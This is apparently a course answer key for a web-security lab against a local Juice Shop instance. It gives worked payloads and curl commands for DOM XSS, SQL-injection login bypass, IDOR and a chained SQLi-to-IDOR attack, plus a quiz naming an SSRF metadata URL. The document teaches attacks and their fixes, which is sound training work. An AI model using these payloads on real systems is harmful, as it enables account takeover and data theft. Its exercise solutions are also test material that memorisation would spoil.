# Answers: Understanding Web Attacks

Course: SEC-100 · Module 19 · Level 100

Full worked solutions to the lab. Try every exercise yourself first - and read the hint sheet before
you read these. Payloads here are harmless proofs of concept against your own local lab only.

Assumes the lab is up (`docker compose up -d`) at <http://127.0.0.1:3000>. Exact ids and account emails
can differ slightly between runs; the technique is what matters.

---

## Exercise 1 - Read and tamper with a request

Open DevTools (F12) -> **Network**, go to **Account -> Login**, enter `a@a.test` / `wrongpass`, submit.

Select the login request. The four facts:

1. **Method and path:** `POST /rest/user/login`.
2. **Status code (failed login):** `401 Unauthorized` (an invalid credential). A *successful* login
   returns `200 OK`.
3. **Request body format:** `Content-Type: application/json`; the body is JSON, e.g.
   `{"email":"a@a.test","password":"wrongpass"}`. The credentials are sent in the body, not the URL.
4. **Where the token is stored:** on a successful login the JSON response contains
   `{"authentication":{"token":"<JWT>", ...}}`. The app saves that JWT in **Local Storage** (DevTools ->
   Application -> Local Storage -> `http://127.0.0.1:3000` -> key `token`), *not* in a cookie, and sends
   it back as `Authorization: Bearer <JWT>` on later requests.

Replaying it from the shell:

```bash
curl -i http://127.0.0.1:3000/rest/user/login \
  -H "Content-Type: application/json" \
  --data '{"email":"a@a.test","password":"wrongpass"}'
# -> HTTP/1.1 401 Unauthorized
```

**Point of the exercise:** every attack below is just this same request with the input changed. You can
read and edit it freely because it is *your* request - the server has no idea who really sent it.

## Exercise 2 - Reflected / DOM XSS

In the search box (magnifying glass, top right), enter:

```html
<iframe src="javascript:alert(`xss`)">
```

Press Enter. The results page renders the iframe, the browser executes the `javascript:` URL as it
loads, and an **`xss` alert pops up**. The green **"DOM XSS"** toast appears and the Score Board marks
it solved.

**Why it works:** the search term is written into the page's DOM via an unsafe binding
(Angular's `innerHTML`/`bypassSecurityTrustHtml` sink) with no output encoding, so your input is parsed
as HTML instead of shown as text. A plain `<script>...</script>` inserted via `innerHTML` does *not*
execute (browsers ignore it there), which is why we use a tag that runs on load - the `<iframe>` with a
`javascript:` URL. `<img src=x onerror=alert(1)>` works for the same reason.

**Real-world impact (not just the alert):** replace `alert(...)` with code that reads the victim's JWT
from Local Storage and sends it to the attacker - instant account takeover. The alert is only the proof
that arbitrary script runs. **Fix:** context-aware output encoding + a Content Security Policy.

## Exercise 3 - SQL-injection login bypass

**Account -> Login.** In the **Email** field enter:

```
' OR 1=1--
```

(note the trailing space after `--`). Put anything in the password field, e.g. `x`. Submit.

You are logged in as the first user in the table - the administrator, **`admin@juice-sh.op`** - with no
valid password. The **"Login Admin"** challenge is marked solved. That email is your "flag."

From the shell, the equivalent request:

```bash
curl -i http://127.0.0.1:3000/rest/user/login \
  -H "Content-Type: application/json" \
  --data '{"email":"'"'"' OR 1=1--","password":"x"}'
# -> 200 OK, and the JSON response contains authentication.token (a JWT)
```

**Why it works:** the login query concatenates the email straight into SQL, roughly
`SELECT * FROM Users WHERE email = '<INPUT>' AND password = '...'`. Your input closes the string,
`OR 1=1` makes the condition always true, and `--` comments out the password check. The DB returns every
user; the app takes the first row. **Fix:** parameterized queries so input is never parsed as SQL.

> Dead end worth knowing: typing just a lone `'` returns a `500` with a SQLite syntax error instead of
> logging you in. That is not a failure - it both *confirms* the field is injectable and solves Exercise
> 6's "Error Handling" challenge. Keep that error in mind for later.

## Exercise 4 - IDOR: read another user's basket

Stay logged in from Exercise 3. Grab your JWT from Local Storage (key `token`) and your basket id
(add an item, watch `GET /rest/basket/<id>` in the Network tab - say your id is `6`). Now request a
different id with your own token:

```bash
TOKEN='<paste your JWT here>'
curl -i http://127.0.0.1:3000/rest/basket/1 \
  -H "Authorization: Bearer $TOKEN"
# -> 200 OK with basket 1's contents, which are not yours
```

The response returns basket `1` even though your session owns basket `6`. The **"View Basket"**
challenge is marked solved. (In the browser you can do the same by changing the basket id the app holds
for your session and reloading; `curl` makes the tampering explicit.)

**Why it works:** the endpoint authenticates you (your JWT is valid) but never **authorizes** the
object - it never checks that basket `1` belongs to *you*. Classic IDOR. **Fix:** a server-side
ownership check on every object access (`WHERE basket.id = :id AND basket.userId = :currentUser`), deny
by default.

## Exercise 5 - Broken access control: find the Score Board

Browse directly to:

```
http://127.0.0.1:3000/#/score-board
```

The Score Board loads, listing every challenge and its solved state. The **"Score Board"** challenge is
itself marked solved.

**Why it works / the lesson:** the page was simply *not linked* from the menu - "security by obscurity."
The route still exists and the server happily serves it to anyone who types it. Unlinked is not
access-controlled. (You could also have found the route by reading the app's JavaScript bundle in the
Sources tab.) **Fix:** protect sensitive routes with real server-side authorization, not by hiding the
link.

## Exercise 6 - Security misconfiguration: headers and errors

**Part 1 - missing headers.**

```bash
curl -I http://127.0.0.1:3000/
```

Inspect the response headers. On this app you will typically find **no `Content-Security-Policy`** and
**no `Strict-Transport-Security`** (and the lab serves plain HTTP, so transport is unprotected), among
others on the OWASP secure-headers list. You will also spot the deliberately odd **`X-Recruiting`**
header - a reminder that a response often leaks more than it needs to. Each missing header removes a
layer of defence: no CSP means a successful XSS has free rein; no HSTS means no enforced HTTPS.

**Part 2 - provoke a verbose error.** The quickest trigger is the one you already saw: put a single
quote in the login email and submit.

```bash
curl -i http://127.0.0.1:3000/rest/user/login \
  -H "Content-Type: application/json" \
  --data '{"email":"'"'"'","password":"x"}'
# -> HTTP 500 with a body disclosing a SQLite error and internal detail
```

The `500` body leaks an unhandled **`SQLITE_ERROR`** message (and in other triggers, stack traces and
file paths). This marks the **"Error Handling"** challenge solved. **Why it matters:** verbose errors
hand an attacker the database engine, query shape and internal structure for free. **Fix:** return a
generic error page to the user and log the detail server-side only; harden configuration and headers.

## Exercise 7 - Capstone: chain and write it up

**The chain (SQLi -> IDOR) in one flow:**

```bash
# 1. Bypass login with SQLi and capture the token in one step:
TOKEN=$(curl -s http://127.0.0.1:3000/rest/user/login \
  -H "Content-Type: application/json" \
  --data '{"email":"'"'"' OR 1=1--","password":"x"}' \
  | python3 -c "import sys,json;print(json.load(sys.stdin)['authentication']['token'])")

# 2. Use that token to read a basket that is not ours:
curl -s http://127.0.0.1:3000/rest/basket/1 \
  -H "Authorization: Bearer $TOKEN" | head
```

One weakness (SQLi) produced a valid admin session; a second (IDOR) then exposed another user's data.
This is how small issues combine into a real breach.

**Findings table (model answer):**

| # | Finding | Example (your PoC) | Impact | Basic fix | OWASP 2021 |
|---|---------|--------------------|--------|-----------|------------|
| 2 | DOM XSS in search | `<iframe src="javascript:alert(\`xss\`)">` executes | Session/JWT theft, account takeover | Output encoding + CSP | A03 Injection |
| 3 | SQLi login bypass | `' OR 1=1--` logs in as admin | Full auth bypass, DB access | Parameterized queries | A03 Injection |
| 4 | IDOR on basket | `GET /rest/basket/1` with own token | Read other users' data | Server-side ownership check | A01 Broken Access Control |
| 5 | Unprotected Score Board | `/#/score-board` reachable directly | Exposure of hidden functionality | Authorize sensitive routes server-side | A01 Broken Access Control |
| 6 | Verbose errors / missing headers | lone `'` -> 500 SQLite error; no CSP/HSTS | Recon, bigger XSS blast radius | Generic errors + secure config/headers | A05 Security Misconfiguration |

**Teardown:** `docker compose down` (see `lab/README.md`).

---

## Self-check quiz

Answers follow the questions.

1. What is the difference between **authentication** and **authorization**, and which one is missing in
   an IDOR?
2. Why does a plain `<script>alert(1)</script>` often fail to run when injected into the DOM, while
   `<img src=x onerror=alert(1)>` succeeds?
3. In the payload `' OR 1=1--`, what does each of the three parts (`'`, `OR 1=1`, `--`) accomplish?
4. The Score Board was reachable just by typing its URL. Why is "we didn't link it" not a security
   control?
5. Name the **primary defence** for each: SQL injection, XSS, CSRF.
6. Juice Shop stores its session token in Local Storage, not an `HttpOnly` cookie. Why does that make a
   successful XSS *more* dangerous here?
7. In the 2021 OWASP Top 10, which category contains XSS, and which category now covers CSRF?
8. Why does HTTPS/TLS **not** protect against SQLi, XSS or IDOR?
9. What is SSRF in one sentence, and give one URL an attacker might feed a vulnerable "fetch from URL"
   feature.
10. Why must all security validation happen on the **server**, even when the browser already checks the
    input?

### Answers

1. **Authentication** proves *who you are*; **authorization** decides *what you are allowed to do*. IDOR
   is a failure of **authorization** - the user is authenticated but the server never checks they own the
   requested object.
2. Browsers do **not** execute `<script>` elements inserted via `innerHTML`/DOM assignment after page
   load. An `<img>` with an `onerror` handler (or an `<iframe>` with a `javascript:` URL) runs its
   handler as the element loads/fails, so script executes without a `<script>` tag.
3. `'` closes the string literal in the SQL query; `OR 1=1` adds an always-true condition so every row
   matches; `--` starts a SQL comment that discards the rest of the query (such as the password check).
4. Not linking a page is **security by obscurity** - the route still exists and the server serves it to
   anyone who requests it. Real access control is a **server-side check** that rejects unauthorized
   users regardless of how they found the URL.
5. SQL injection -> **parameterized queries / prepared statements**; XSS -> **context-aware output
   encoding (plus CSP)**; CSRF -> **anti-CSRF tokens (plus `SameSite` cookies)**.
6. A cookie marked **`HttpOnly`** cannot be read by JavaScript, so XSS cannot steal it. A token in Local
   Storage **is** readable by any script on the page, so a single XSS can exfiltrate the session token
   and take over the account.
7. XSS is in **A03: Injection**. CSRF is covered under **A01: Broken Access Control** (it was its own
   category back in 2013 but is not in 2021).
8. TLS only protects data **in transit** against eavesdropping/tampering on the wire. SQLi, XSS and IDOR
   are flaws in how the *application* handles a request once it arrives - the malicious request travels
   over the encrypted channel just fine and is processed insecurely at the other end.
9. **SSRF** is tricking the server into making HTTP requests to destinations of the attacker's choosing.
   Example target: `http://169.254.169.254/latest/meta-data/` (cloud metadata) or `http://localhost/admin`
   (an internal-only service).
10. Anything the browser enforces, an attacker bypasses by sending the request directly (e.g. with
    `curl`), skipping the page's JavaScript entirely. Client-side checks are for user experience; only
    server-side checks actually constrain what an attacker can do.
